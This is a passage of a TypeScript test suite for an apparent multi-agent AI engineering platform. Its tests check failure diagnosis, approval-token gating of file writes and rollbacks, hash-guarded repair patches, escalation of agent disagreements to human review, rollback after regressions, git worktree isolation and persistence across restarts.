    const baseUrl = `http://127.0.0.1:${addr.port}`;
    const sess = issueSessionToken('workspace');
    const headers: Record<string, string> = {
      'Content-Type': 'application/json',
      'X-Minato-Session': sess.token,
      'X-Minato-CSRF': sess.csrfToken,
    };

    try {
      const ovRes = await fetch(`${baseUrl}/api/engineering/overview`, { headers });
      expect(ovRes.status).toBe(200);
      const ovJson = (await ovRes.json()) as { overview: { workflows: { catalogCount: number } } };
      expect(ovJson.overview.workflows.catalogCount).toBe(15);

      const repRes = await fetch(`${baseUrl}/api/global-chat/runs/run-http-1/report?format=markdown`, { headers });
      expect(repRes.status).toBe(200);
      const repJson = (await repRes.json()) as { content: string };
      expect(repJson.content).toContain('run-http-1');

      const decRes = await fetch(`${baseUrl}/api/global-chat/runs/run-http-1/decision`, {
        method: 'POST',
        headers,
        body: JSON.stringify({ decision: 'approved' }),
      });
      expect(decRes.status).toBe(200);

      const bkpRes = await fetch(`${baseUrl}/api/engineering/persistence/backup`, {
        method: 'POST',
        headers,
        body: JSON.stringify({ storeName: 'skills' }),
      });
      const bkpJson = (await bkpRes.json()) as { backup: { id: string } };
      expect(bkpJson.backup.id).toBeTruthy();

      const unapprovedRb = await fetch(`${baseUrl}/api/engineering/persistence/rollback`, {
        method: 'POST',
        headers,
        body: JSON.stringify({ backupId: bkpJson.backup.id }),
      });
      expect(unapprovedRb.status).toBe(403);

      const approvalToken = issueApprovalToken(
        'engineering_migration',
        hashPayload({ backupId: bkpJson.backup.id })
      );
      const approvedRb = await fetch(`${baseUrl}/api/engineering/persistence/rollback`, {
        method: 'POST',
        headers,
        body: JSON.stringify({ backupId: bkpJson.backup.id, approvalToken }),
      });
      expect(approvedRb.status).toBe(200);
    } finally {
      await new Promise<void>((resolve) => server.close(() => resolve()));
    }
  });

  it('15. Failure simulations: down provider, invalid key, exhausted quota, timeout, malformed JSON & failed subprocess checks', async () => {
    const usage = new UsageTracker(path.join(tmpRoot, 'fail-usage'));
    const registry = new ProviderRegistry(usage);
    const ws = new WorkspaceManager(path.join(tmpRoot, 'fail-ws'));
    ws.authorizeProject(brokenProjectDir);
    const logs = new IntelligenceLogCenter(path.join(tmpRoot, 'fail-logs'));
    const continuity = new TaskContinuityManager(path.join(tmpRoot, 'fail-cont'));
    const supervisor = new MinatoAutonomousSupervisor({
      logs,
      continuity,
      providers: registry,
      workspace: ws,
      usageTracker: usage,
    });

    expect(
      supervisor.diagnoseFailure('ECONNREFUSED 127.0.0.1:11434', { providerName: 'Ollama' }).errorType
    ).toBe('connection_error');
    expect(
      supervisor.diagnoseFailure('HTTP 401 Invalid API key provided', { providerName: 'Groq' }).errorType
    ).toBe('invalid_key');
    expect(
      supervisor.diagnoseFailure('HTTP 429 insufficient_quota billing limit reached', { providerName: 'OpenRouter' }).errorType
    ).toBe('quota_exhausted');
    expect(
      supervisor.diagnoseFailure('Request aborted', { timeoutTriggered: true, providerName: 'Gemini' }).errorType
    ).toBe('timeout');
    expect(
      supervisor.diagnoseFailure('Empty or malformed JSON output from model', { providerName: 'Pollinations' }).errorType
    ).toBe('empty_or_malformed');
    expect(
      supervisor.diagnoseFailure('Aborted by user', { cancelledByUser: true }).recommendedAction
    ).toBe('none_user_cancelled');

    // Real failed tests & failed build execution via QualityGateRunner
    const gates = new QualityGateRunner();
    const qg = await gates.runAll({
      workspace: ws,
      projectPath: brokenProjectDir,
      agents: [],
      runSubprocessChecks: true,
    });
    const unitTestCheck = qg.checks.find((c) => c.key === 'unit_tests');
    const buildCheck = qg.checks.find((c) => c.key === 'build');
    expect(unitTestCheck?.status).toBe('FAIL');
    expect(buildCheck?.status).toBe('FAIL');
    expect(qg.overallStatus).toBe('FAIL');
  });

  it('16. E2E Scenario A: Controlled implementation & documentation workflows gate writes behind approvalToken, apply real files, and persist Quality Gate reports', async () => {
    const e2eDir = path.join(tmpRoot, 'e2e-scenario-a');
    const projDir = path.join(e2eDir, 'project');
    fs.cpSync(nonGitProjectDir, projDir, { recursive: true });

    const dataDir = path.join(e2eDir, 'data');
    const core = new MinatoEngineeringCore(dataDir);
    const store = new StudioStore(dataDir);
    const usage = new UsageTracker(dataDir);
    const registry = new ProviderRegistry(usage);
    const ws = new WorkspaceManager(dataDir);
    ws.authorizeProject(projDir);
    const uploadStore = new UploadAnalyzerStore();
    const logs = new IntelligenceLogCenter(dataDir);
    const orchestrator = new GlobalOrchestrator(
      registry,
      store,
      ws,
      uploadStore,
      usage,
      undefined,
      { engineering: core }
    );

    const app = express();
    app.use(express.json());
    app.use('/api', requireApiSession);
    app.use(
      '/api/engineering',
      createEngineeringRouter({
        core,
        studioStore: store,
        workspace: ws,
        usageTracker: usage,
        orchestrator,
        providers: registry,
        logs,
      })
    );

    const server = http.createServer(app);
    await new Promise<void>((resolve) => server.listen(0, '127.0.0.1', () => resolve()));
    const addr = server.address() as { port: number };
    const baseUrl = `http://127.0.0.1:${addr.port}`;
    const sess = issueSessionToken('workspace');
    const headers: Record<string, string> = {
      'Content-Type': 'application/json',
      'X-Minato-Session': sess.token,
      'X-Minato-CSRF': sess.csrfToken,
    };

    try {
      const unapprovedRes = await fetch(`${baseUrl}/api/engineering/workflows/run`, {
        method: 'POST',
        headers,
        body: JSON.stringify({
          workflowId: 'implementation',
          objective: 'Add greet helper',
          projectPath: projDir,
          allowWorkspaceWrite: true,
          proposedChanges: [
            {
              path: 'src/greet.ts',
              action: 'create',
              reason: 'Add greeting utility',
              content: 'export function greet(name: string) { return `hi ${name}`; }\n',
            },
          ],
        }),
      });
      expect(unapprovedRes.status).toBe(403);
      expect(fs.existsSync(path.join(projDir, 'src', 'greet.ts'))).toBe(false);

      const approvalToken = issueApprovalToken(
        'engineering_workflow_exec',
        hashPayload({
          workflowId: 'implementation',
          projectPath: projDir,
          objective: 'Add greet helper',
        })
      );
      const approvedRes = await fetch(`${baseUrl}/api/engineering/workflows/run`, {
        method: 'POST',
        headers,
        body: JSON.stringify({
          workflowId: 'implementation',
          objective: 'Add greet helper',
          projectPath: projDir,
          allowWorkspaceWrite: true,
          approvalToken,
          proposedChanges: [
            {
              path: 'src/greet.ts',
              action: 'create',
              reason: 'Add greeting utility',
              content: 'export function greet(name: string) { return `hi ${name}`; }\n',
            },
          ],
        }),
      });
      expect(approvedRes.status).toBe(200);
      const approvedJson = (await approvedRes.json()) as {
        run: {
          status: string;
          approvalState?: string;
          touchedFiles?: string[];
          qualityGateReportId?: string;
          preparedChanges?: Array<{ patchHash?: string; applied: boolean; diff: string }>;
        };
      };
      expect(approvedJson.run.status).toBe('completed');
      expect(approvedJson.run.approvalState).toBe('approved');
      expect(approvedJson.run.touchedFiles).toContain('src/greet.ts');
      expect(approvedJson.run.qualityGateReportId).toBeTruthy();
      expect(approvedJson.run.preparedChanges?.[0]?.applied).toBe(true);
      expect(approvedJson.run.preparedChanges?.[0]?.patchHash).toMatch(/^[a-f0-9]{64}$/);
      expect(fs.existsSync(path.join(projDir, 'src', 'greet.ts'))).toBe(true);

      const qgRes = await fetch(`${baseUrl}/api/engineering/quality-gates`, { headers });
      expect(qgRes.status).toBe(200);
      const qgJson = (await qgRes.json()) as { reports: Array<{ id: string }> };
      expect(qgJson.reports.some((r) => r.id === approvedJson.run.qualityGateReportId)).toBe(true);

      const docRun = await core.workflows.execute({
        workflowId: 'documentation',
        objective: 'Generate architecture summary',
        projectPath: projDir,
        workspace: ws,
        studioStore: store,
        skills: core.skills,
        learning: core.learning,
        evaluation: core.evaluation,
        bus: core.bus,
        allowWorkspaceWrite: true,
        approved: true,
      });
      expect(docRun.status).toBe('completed');
      expect(docRun.touchedFiles).toContain('ARCHITECTURE_MINATO.md');
      expect(fs.existsSync(path.join(projDir, 'ARCHITECTURE_MINATO.md'))).toBe(true);
    } finally {
      await new Promise<void>((resolve) => server.close(() => resolve()));
    }
  });

  it('17. E2E Scenario B: Staged repair preview, hash-guarded apply, and ContinuousLearning candidate extraction', async () => {
    const e2eDir = path.join(tmpRoot, 'e2e-scenario-b');
    const projDir = path.join(e2eDir, 'project');
    fs.cpSync(nonGitProjectDir, projDir, { recursive: true });

    const dataDir = path.join(e2eDir, 'data');
    const core = new MinatoEngineeringCore(dataDir);
    const usage = new UsageTracker(dataDir);
    const registry = new ProviderRegistry(usage);
    const ws = new WorkspaceManager(dataDir);
    ws.authorizeProject(projDir);
    const logs = new IntelligenceLogCenter(dataDir);
    const continuity = new TaskContinuityManager(dataDir);
    const supervisor = new MinatoAutonomousSupervisor({
      logs,
      continuity,
      providers: registry,
      workspace: ws,
      usageTracker: usage,
    });
    const repairEngine = new MinatoAutonomousRepairEngine({
      supervisor,
      providers: registry,
      workspace: ws,
      usageTracker: usage,
      learning: core.learning,
    });

    const patchProposal = JSON.stringify({
      summary: 'Trim whitespace safely in helper.ts',
      riskScore: 1,
      confidence: 0.92,
      proposedActions: ['Guard empty string in src/helper.ts'],
      changes: [
        {
          path: 'src/helper.ts',
          action: 'modify',
          reason: 'Handle empty input safely',
          content: "export function helper(val: string) { return (val || '').trim(); }\n",
        },
      ],
    });
    const askSpy = vi.spyOn(registry, 'ask').mockResolvedValue({
      provider: 'Pollinations',
      model: 'openai',
      response: patchProposal,
      usedFallback: false,
      attempted: [],
    });

    try {
      const preview = await repairEngine.stageRepairPreview({
        projectPath: projDir,
        taskDescription: 'Fix helper trim edge case',
        maxConsultedModels: 1,
      });
      expect(preview.staged).not.toBeNull();
      const staged = preview.staged!;
      expect(staged.patchHash).toMatch(/^[a-f0-9]{64}$/);
      expect(staged.files[0]?.path).toBe('src/helper.ts');
      expect(staged.files[0]?.diff).toContain('@@');
      // Staging must not write to disk
      expect(fs.readFileSync(path.join(projDir, 'src', 'helper.ts'), 'utf-8')).toContain(
        'return val.trim();'
      );

      await expect(
        repairEngine.runRepairCycle({
          projectPath: projDir,
          taskDescription: 'Fix helper trim edge case',
          approvedWrite: true,
          approvedExec: false,
          expectedPatchHash: 'deadbeef',
          maxConsultedModels: 1,
        })
      ).rejects.toThrow(/parche calculado cambi[oó]/i);

      const applied = await repairEngine.runRepairCycle({
        projectPath: projDir,
        taskDescription: 'Fix helper trim edge case',
        approvedWrite: true,
        approvedExec: false,
        expectedPatchHash: staged.patchHash,
        maxConsultedModels: 1,
      });
      expect(applied.rolledBack).toBe(false);
      expect(applied.appliedFiles).toContain('src/helper.ts');
      expect(fs.readFileSync(path.join(projDir, 'src', 'helper.ts'), 'utf-8')).toContain(
        "(val || '').trim()"
      );
      expect(core.learning.list().some((l) => l.origin === 'repair_engine')).toBe(true);
    } finally {
      askSpy.mockRestore();
    }
  });

  it('18. E2E Scenario C: Multi-agent disagreement logs contradictions on ConsensusEngine and EngineeringMessageBus', () => {
    const pm = new VersionedPersistenceManager(path.join(tmpRoot, 'e2e-scenario-c'));
    const bus = new EngineeringMessageBus(pm);
    const consensus = new ConsensusEngine();

    const evalRes = consensus.evaluate([
      {
        agentId: 'a-arch',
        agentName: 'Architect',
        role: 'architect',
        providerName: 'Groq',
        modelId: 'llama-3.3-70b',
        diagnosis: 'Delete auth middleware file',
        rootCause: 'Auth conflict',
        proposedActions: ['remove auth.ts'],
        affectedFiles: ['src/auth.ts'],
        requiredTests: [],
        evidence: ['src/auth.ts:10'],
        riskScore: 9,
        confidence: 0.85,
        testVerified: false,
      },
      {
        agentId: 'a-sec',
        agentName: 'Auditor',
        role: 'auditor',
        providerName: 'Gemini',
        modelId: 'gemini-2.5-flash',
        diagnosis: 'Preserve auth middleware and fix JWT expiry',
        rootCause: 'Missing exp claim check',
        proposedActions: ['keep auth.ts and check exp'],
        affectedFiles: ['src/jwt.ts'],
        requiredTests: ['tests/jwt.test.ts'],
        evidence: ['src/jwt.ts:24'],
        riskScore: 2,
        confidence: 0.9,
        testVerified: true,
      },
    ]);

    expect(['Disagreement', 'Escalated']).toContain(evalRes.status);
    expect(evalRes.contradictions.length).toBeGreaterThanOrEqual(1);
    expect(evalRes.requiresHumanReview).toBe(true);

    for (const contradiction of evalRes.contradictions) {
      bus.publish({
        runId: 'run-disagree-e2e',
        round: 1,
        phase: 'REVIEW',
        fromAgentId: 'consensus-engine',
        fromAgentName: 'ConsensusEngine',
        toAgentId: 'all',
        type: 'contradiction',
        summary: contradiction,
        content: evalRes.reason || contradiction,
        references: [],
        evidence: evalRes.missingEvidence,
        dependencies: [],
      });
    }
    const msgs = bus.listForRun('run-disagree-e2e');
    expect(msgs.some((m) => m.type === 'contradiction')).toBe(true);
  });

  it('19. E2E Scenario D: Regression during implementation workflow triggers atomic rollback to original SHA-256', async () => {
    const e2eDir = path.join(tmpRoot, 'e2e-scenario-d');
    const projDir = path.join(e2eDir, 'broken-copy');
    fs.cpSync(brokenProjectDir, projDir, { recursive: true });

    const beforeBadSha = crypto
      .createHash('sha256')
      .update(fs.readFileSync(path.join(projDir, 'src', 'bad.ts'), 'utf-8'), 'utf-8')
      .digest('hex');

    const core = new MinatoEngineeringCore(path.join(e2eDir, 'data'));
    const ws = new WorkspaceManager(path.join(e2eDir, 'ws'));
    ws.authorizeProject(projDir);
    const store = new StudioStore(path.join(e2eDir, 'store'));

    const run = await core.workflows.execute({
      workflowId: 'implementation',
      objective: 'Modify bad.ts and add extra.ts with failing tests',
      projectPath: projDir,
      workspace: ws,
      studioStore: store,
      skills: core.skills,
      learning: core.learning,
      evaluation: core.evaluation,
      bus: core.bus,
      runSubprocessChecks: true,
      allowWorkspaceWrite: true,
      approved: true,
      proposedChanges: [
        {
          path: 'src/bad.ts',
          action: 'modify',
          reason: 'Simulate regression edit',
          content: 'export function brokenMod() { return 42; }\n',
        },
        {
          path: 'src/extra.ts',
          action: 'create',
          reason: 'Simulate created file before rollback',
          content: 'export const extra = 1;\n',
        },
      ],
    });

    expect(run.status).toBe('failed');
    expect(run.error || '').toMatch(/rollback/i);
    const afterBadSha = crypto
      .createHash('sha256')
      .update(fs.readFileSync(path.join(projDir, 'src', 'bad.ts'), 'utf-8'), 'utf-8')
      .digest('hex');
    expect(afterBadSha).toBe(beforeBadSha);
    expect(fs.existsSync(path.join(projDir, 'src', 'extra.ts'))).toBe(false);
  });

  it('20. E2E Scenario E: Git worktree isolation protects dirty main branch and supports diff + clean merge', async () => {
    const repoDir = path.join(tmpRoot, 'e2e-scenario-e-git');
    fs.mkdirSync(repoDir, { recursive: true });
    fs.writeFileSync(path.join(repoDir, 'README.md'), '# Repo E\n', 'utf-8');
    await execFileAsync('git', ['init'], { cwd: repoDir });
    await execFileAsync('git', ['config', 'user.email', 'test@minato.local'], { cwd: repoDir });
    await execFileAsync('git', ['config', 'user.name', 'Minato Test'], { cwd: repoDir });
    await execFileAsync('git', ['add', '.'], { cwd: repoDir });
    await execFileAsync('git', ['commit', '-m', 'Initial commit'], { cwd: repoDir });

    const isolation = new WorkspaceIsolationManager();
    const wt = await isolation.createIsolatedWorktree(repoDir, 'e2e-feature');
    expect(wt.status).toBe('active');

    fs.writeFileSync(path.join(wt.worktreePath, 'feature.ts'), 'export const feature = true;\n', 'utf-8');
    await execFileAsync('git', ['add', '.'], { cwd: wt.worktreePath });
    await execFileAsync('git', ['commit', '-m', 'Add feature in worktree'], { cwd: wt.worktreePath });

    const diffRes = await isolation.diffWorktree(repoDir, wt.worktreePath);
    expect(diffRes.aheadCommits).toBeGreaterThanOrEqual(1);
    expect(diffRes.changedFiles).toContain('feature.ts');

    // Unapproved merge must throw
    await expect(
      isolation.mergeWorktree(repoDir, wt.worktreePath, false)
    ).rejects.toThrow();

    // Dirty main branch must reject merge cleanly to prevent losing user edits
    const dirtyFile = path.join(repoDir, 'uncommitted.txt');
    fs.writeFileSync(dirtyFile, 'user local work\n', 'utf-8');
    await expect(
      isolation.mergeWorktree(repoDir, wt.worktreePath, true)
    ).rejects.toThrow(/cambios locales/i);

    // Remove uncommitted file and merge cleanly
    fs.unlinkSync(dirtyFile);
    const merged = await isolation.mergeWorktree(repoDir, wt.worktreePath, true);
    expect(merged.merged).toBe(true);
    expect(fs.existsSync(path.join(repoDir, 'feature.ts'))).toBe(true);

    await isolation.cleanupWorktree(repoDir, wt.worktreePath);
  });

  it('21. E2E Scenario F: Versioned persistence survives full subsystem re-instantiation across restarts', async () => {
    const e2eDir = path.join(tmpRoot, 'e2e-scenario-f-persist');
    const projDir = path.join(e2eDir, 'project');
    fs.cpSync(nonGitProjectDir, projDir, { recursive: true });
    const dataDir = path.join(e2eDir, 'data');

    const core1 = new MinatoEngineeringCore(dataDir);
    const ws1 = new WorkspaceManager(dataDir);
    ws1.authorizeProject(projDir);
    const store1 = new StudioStore(dataDir);
    const continuity1 = new TaskContinuityManager(dataDir);
    const logs1 = new IntelligenceLogCenter(dataDir);

    await core1.workflows.execute({
      workflowId: 'verify',
      objective: 'Verify restart persistence',
      projectPath: projDir,
      workspace: ws1,
      studioStore: store1,
      skills: core1.skills,
      learning: core1.learning,
      evaluation: core1.evaluation,
      bus: core1.bus,
    });
    await core1.qualityGates.runAll({
      workspace: ws1,
      projectPath: projDir,
      agents: store1.listAgents(),
      runSubprocessChecks: false,
    });
    core1.evaluation.runBuiltinSuite();
    core1.learning.recordCandidate({
      title: 'Restart persisted pattern',
      pattern: 'Store verification after restart',
      trigger: 'restart_check',
      context: projDir,
      recommendedAction: 'Load stores from disk cleanly',
      evidence: ['tests/engineeringCore.test.ts'],
      confidence: 0.88,
      origin: 'manual',
    });
    continuity1.saveCheckpoint({
      taskId: 'task-persist-1',
      run: {
        id: 'run-persist-1',
        sessionId: 'sess-p1',
        instruction: 'Persist check',
        mode: 'rounds',
        maxRounds: 1,
        freeModeOnly: true,
        orchestratorProvider: 'Pollinations',
        orchestratorModel: 'openai-fast',
        status: 'paused',
        createdAt: new Date().toISOString(),
        rounds: [],
        finalSynthesis: '',
        liveNotes: [],
      },
      currentRound: 1,
      projectPath: projDir,
      status: 'active',
      completedAgentIds: [],
      failedAgentIds: [],
      cancelledByUser: false,
    });
    logs1.recordIncident({
      agentName: 'Supervisor',
      providerName: 'System',
      modelId: 'internal',
      operation: 'restart_probe',
      componentOrFile: 'server/engineering/persistence.ts',
      errorType: 'warning',
      originalTechnicalMessage: 'Synthetic restart check incident',
      probableCause: 'E2E test check',
      diagnosis: 'Healthy persistence check',
      proposedSolution: 'Verify reload',
      severity: 'info',
      origin: 'system',
    });

    // Simulate process restart with fresh instances pointing to same dataDir
    const core2 = new MinatoEngineeringCore(dataDir);
    const continuity2 = new TaskContinuityManager(dataDir);
    const logs2 = new IntelligenceLogCenter(dataDir);

    expect(core2.workflows.listRuns(20).some((r) => r.objective === 'Verify restart persistence')).toBe(true);
    expect(core2.qualityGates.listReports(10).length).toBeGreaterThanOrEqual(1);
    expect(core2.evaluation.listRuns(10).length).toBeGreaterThanOrEqual(3);
    expect(core2.learning.list().some((l) => l.title === 'Restart persisted pattern')).toBe(true);
    expect(core2.bus.listRecent(20).length).toBeGreaterThanOrEqual(1);
    expect(continuity2.listCheckpoints().some((c) => c.runId === 'run-persist-1')).toBe(true);
    expect(logs2.listIncidents().some((i) => i.operation === 'restart_probe')).toBe(true);

    const health = core2.persistence.inspectHealth([
      'skills',
      'learnings',
      'evaluations',
      'workflows',
      'bus-messages',
      'quality-gates',
    ]);
    expect(health.healthy).toBe(true);
    expect(health.corruptedStores).toHaveLength(0);
  });
});
